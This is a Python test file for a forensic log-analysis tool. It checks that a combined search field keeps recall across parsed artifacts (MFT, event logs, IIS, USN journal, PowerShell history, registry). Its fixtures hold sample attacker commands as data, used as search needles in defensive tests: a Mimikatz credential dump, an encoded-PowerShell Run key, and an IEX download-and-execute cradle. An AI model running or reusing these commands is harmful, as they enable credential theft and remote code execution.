"""Recall proof & T4 hardening tests for search_blob, enrichments, IIS, and Registry."""

from __future__ import annotations

import json
from pathlib import Path
from unittest.mock import MagicMock, patch

from django.test import SimpleTestCase

from processor.parsers.PowerShell.ConsoleHistory.console_history import (
    enrich_console_history_timestamps,
)
from processor.parsers.iis.iis2es import IisParser
from processor.parsers.registry.registry import RegistryParser, _truncate_keyword_utf8
from processor.parsers.search_blob import SEARCH_BLOB_MAX_BYTES, build_search_blob
from processor.parsers.usnjrnl.path_enrichment import (
    PATH_STATUS_RESOLVED,
    PathResolveResult,
    build_update_doc,
)

# Mirrors SEARCHABLE_FIELDS in frontend/findevilanalyzer/lib/classic-search-query.ts.
SEARCHABLE_FIELDS: tuple[str, ...] = (
    "FullPath",
    "file.path",
    "file.name",
    "key_path",
    "value_name",
    "message",
    "Event.System.Channel",
    "filename",
    "cmdline",
    "detection_name",
    "service_name",
    "unmapped.navigation_path",
    "data",
    "av_signature",
)


def _lookup_dotted(doc: dict, field: str) -> str | None:
    cur: object = doc
    for part in field.split("."):
        if not isinstance(cur, dict) or part not in cur:
            return None
        cur = cur[part]
    return None if cur is None else str(cur)


def _keyword_fallback_matches(doc: dict, needle: str) -> bool:
    needle_l = needle.lower()
    for field in SEARCHABLE_FIELDS:
        val = _lookup_dotted(doc, field)
        if val is not None and needle_l in val.lower():
            return True
    return False


def _search_blob_matches(doc: dict, needle: str) -> bool:
    blob = (doc.get("search_blob") or "").lower()
    raw_needle = needle.lower()
    json_needle = json.dumps(needle, ensure_ascii=False)[1:-1].lower()
    return raw_needle in blob or json_needle in blob


class SearchBlobRecallProofTests(SimpleTestCase):
    def test_mft_search_blob_keeps_exact_legacy_serialization(self):
        sample_path = (
            Path(__file__).resolve().parent / "mft" / "samples" / "sample_mft_ocsf_bulk.ndjson"
        )
        lines = [
            line for line in sample_path.read_text(encoding="utf-8").splitlines() if line.strip()
        ]
        self.assertGreaterEqual(len(lines), 1)
        for line in lines:
            _, raw_src = line.split("\t", 1)
            doc = json.loads(raw_src)
            doc_without_blob = {k: v for k, v in doc.items() if k != "search_blob"}
            expected = json.dumps(
                doc_without_blob, default=str, ensure_ascii=False, separators=(",", ":")
            )[:SEARCH_BLOB_MAX_BYTES]
            self.assertEqual(build_search_blob(doc_without_blob), expected)

    def test_evtx_dedupe_drops_duplicate_raw_event_data_and_keeps_recall(self):
        long_raw = "X" * 10000
        doc = {
            "type": "evtx",
            "case_name": "contoso",
            "system_name": "WS-01",
            "message": "Logon failure for evil_svc_account",
            "Event": {"System": {"Channel": "Security"}},
            "event_data": {"SubjectUserName": "evil_svc_account", "TargetDomain": "CONTOSO"},
            "unmapped": {
                "evtx_event_data": {
                    "SubjectUserName": "evil_svc_account",
                    "TargetDomain": "CONTOSO",
                },
                "extra_marker": "unique_evtx_marker_991",
            },
            "raw_data": long_raw,
        }
        blob = build_search_blob(doc)
        self.assertIn("unique_evtx_marker_991", blob)
        self.assertNotIn("evtx_event_data", blob)
        self.assertLessEqual(len(blob.encode("utf-8")), SEARCH_BLOB_MAX_BYTES)

        doc_with_blob = {**doc, "search_blob": blob}
        for needle in ("evil_svc_account", "Security", "unique_evtx_marker_991"):
            self.assertTrue(_search_blob_matches(doc_with_blob, needle))

    def test_iis_dedupe_places_structured_fields_before_long_raw_data(self):
        doc = {
            "type": "iis",
            "case_name": "contoso",
            "system_name": "WEB-01",
            "raw_data": "GET /index.php " + ("padding_" * 1500) + " tail_token",
            "http_request": {
                "user_agent": "Mozilla/5.0 CobaltStrikeBeacon",
                "url": {"path": "/api/upload.ashx", "query_string": "cmd=whoami"},
            },
            "unmapped": {
                "iis": {
                    "user_agent_raw": "Mozilla/5.0 CobaltStrikeBeacon",
                    "log_file": "u_ex260101.log",
                }
            },
        }
        blob = build_search_blob(doc)
        self.assertIn("CobaltStrikeBeacon", blob)
        self.assertIn("/api/upload.ashx", blob)
        self.assertIn("cmd=whoami", blob)
        self.assertNotIn("user_agent_raw", blob)
        self.assertLessEqual(len(blob.encode("utf-8")), SEARCH_BLOB_MAX_BYTES)

    def test_usn_path_enrichment_refreshes_search_blob(self):
        source = {
            "type": "usnjrnl",
            "case_name": "contoso",
            "system_name": "WS-01",
            "file": {"name": "payload.exe", "path": "payload.exe"},
            "unmapped": {"pMftEntryNumber": 42, "pMftSeqNumber": 1},
        }
        resolved = PathResolveResult(
            status=PATH_STATUS_RESOLVED,
            file_path="C:\\Users\\alice\\AppData\\Local\\Temp\\payload.exe",
        )
        update = build_update_doc(resolved, "payload.exe", source=source)
        self.assertIn("search_blob", update)
        self.assertIn(
            "C:\\\\Users\\\\alice\\\\AppData\\\\Local\\\\Temp\\\\payload.exe", update["search_blob"]
        )

        enriched = {
            **source,
            "file": update["file"],
            "unmapped": {**source["unmapped"], **update["unmapped"]},
            "search_blob": update["search_blob"],
        }
        self.assertEqual(
            _keyword_fallback_matches(enriched, "AppData\\Local\\Temp\\payload.exe"),
            _search_blob_matches(enriched, "AppData\\Local\\Temp\\payload.exe"),
        )

    def test_console_history_enrichment_refreshes_search_blob(self):
        mock_es = MagicMock()
        mock_es.search.return_value = {
            "hits": {
                "hits": [
                    {
                        "_id": "ch-1",
                        "_source": {
                            "type": "console_history",
                            "case_name": "contoso",
                            "system_name": "WS-01",
                            "cmdline": "Invoke-Mimikatz -DumpCreds",
                            "time": 0,
                            "unmapped": {
                                "source_file": "contoso/WS-01/Users/alice/ConsoleHost_history.txt",
                                "is_last_command": True,
                            },
                        },
                    }
                ]
            }
        }
        with (
            patch(
                "processor.parsers.PowerShell.ConsoleHistory.console_history.lookup_mft_last_modified_ms",
                return_value=1735689600000,
            ),
            patch(
                "processor.parsers.PowerShell.ConsoleHistory.console_history.helpers.bulk",
                return_value=(1, 0),
            ) as mock_bulk,
        ):
            updated = enrich_console_history_timestamps(mock_es, "contoso", "WS-01")

        self.assertEqual(updated, 1)
        actions = mock_bulk.call_args.args[1]
        doc = actions[0]["doc"]
        self.assertIn("search_blob", doc)
        self.assertIn("Invoke-Mimikatz -DumpCreds", doc["search_blob"])
        self.assertIn("2025-01-01T00:00:00", doc["search_blob"])

    def test_recall_parity_across_all_searchable_fields(self):
        corpus = [
            {
                "type": "mft",
                "FullPath": "C:\\Windows\\Temp\\dropper.exe",
                "file": {"path": "C:\\Windows\\Temp\\dropper.exe", "name": "dropper.exe"},
            },
            {
                "type": "registry",
                "key_path": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                "value_name": "UpdaterTask",
                "data": "powershell -enc SQBFAFgA",
            },
            {
                "type": "evtx",
                "message": "Service Control Manager started evilsvc",
                "Event": {"System": {"Channel": "System"}},
                "service_name": "evilsvc",
            },
            {
                "type": "defender",
                "detection_name": "Trojan:Win32/Mimikatz",
                "av_signature": "Sig2026-XYZ",
                "filename": "mimikatz.exe",
            },
            {
                "type": "powershell",
                "cmdline": "IEX (New-Object Net.WebClient).DownloadString('http://x')",
            },
            {
                "type": "shellbags",
                "unmapped": {"navigation_path": "Desktop\\SecretVault\\Tools"},
            },
        ]
        indexed = [{**doc, "search_blob": build_search_blob(doc)} for doc in corpus]
        needles = [
            "dropper.exe",
            "CurrentVersion\\Run",
            "UpdaterTask",
            "SQBFAFgA",
            "evilsvc",
            "System",
            "Trojan:Win32/Mimikatz",
            "Sig2026-XYZ",
            "mimikatz.exe",
            "DownloadString",
            "SecretVault\\Tools",
        ]
        for needle in needles:
            kw_ids = {i for i, d in enumerate(indexed) if _keyword_fallback_matches(d, needle)}
            blob_ids = {i for i, d in enumerate(indexed) if _search_blob_matches(d, needle)}
            self.assertEqual(kw_ids, blob_ids, msg=f"Recall mismatch for needle={needle!r}")


class RegistryAndIisMappingHardeningTests(SimpleTestCase):
    def test_truncate_keyword_utf8_respects_32766_byte_limit(self):
        emoji = "🔥" * 10000  # 40,000 UTF-8 bytes, 10,000 chars
        truncated_emoji = _truncate_keyword_utf8(emoji)
        self.assertTrue(truncated_emoji.endswith("..truncated"))
        self.assertLessEqual(len(truncated_emoji.encode("utf-8")), 32766)

        cjk = "日本語" * 4000  # 36,000 UTF-8 bytes, 12,000 chars (< 32,700 chars!)
        truncated_cjk = _truncate_keyword_utf8(cjk)
        self.assertTrue(truncated_cjk.endswith("..truncated"))
        self.assertLessEqual(len(truncated_cjk.encode("utf-8")), 32766)

        short = "normal ascii value"
        self.assertEqual(_truncate_keyword_utf8(short), short)

    def test_registry_mapping_sets_data_ignore_above_32766(self):
        props = RegistryParser().get_index_mapping()["mappings"]["properties"]
        self.assertEqual(props["data"], {"type": "keyword", "ignore_above": 32766})

    def test_iis_mapping_uses_flattened_and_declares_tags(self):
        props = IisParser().get_index_mapping()["mappings"]["properties"]
        self.assertEqual(props["tags"], {"type": "keyword"})
        self.assertEqual(
            props["http_request"]["properties"]["http_headers"],
            {"type": "flattened"},
        )
        self.assertEqual(
            props["unmapped"]["properties"]["iis"]["properties"]["custom"],
            {"type": "flattened"},
        )
